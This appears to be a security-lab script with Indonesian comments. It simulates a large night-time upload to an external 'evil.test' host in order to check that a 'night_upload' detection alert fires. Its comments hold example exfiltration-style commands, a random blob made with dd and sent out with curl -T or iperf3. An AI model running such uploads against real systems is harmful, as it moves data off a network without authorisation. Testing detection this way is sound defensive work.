#!/usr/bin/env bash
# Kartu: Night upload — kirim file besar keluar di luar jam kerja.
# Owner: M6. Lengkapi IP tujuan + ukuran file sesuai lab.
set -euo pipefail

TARGET_IP="${TARGET_IP:-203.0.113.81}"   # ext (evil.test) di zona internet
SIZE_MB="${SIZE_MB:-80}"

echo "[night_upload] mengirim ${SIZE_MB} MB ke ${TARGET_IP} ..."
# Contoh dengan iperf3 (server harus jalan di TARGET_IP):
#   iperf3 -c "$TARGET_IP" -t 30 -n "${SIZE_MB}M"
# Alternatif scp / curl -T:
#   dd if=/dev/urandom of=/tmp/blob bs=1M count="$SIZE_MB"
#   curl -T /tmp/blob "http://${TARGET_IP}/upload"
echo "TODO(M6): isi perintah di atas, lalu cek alert night_upload muncul."
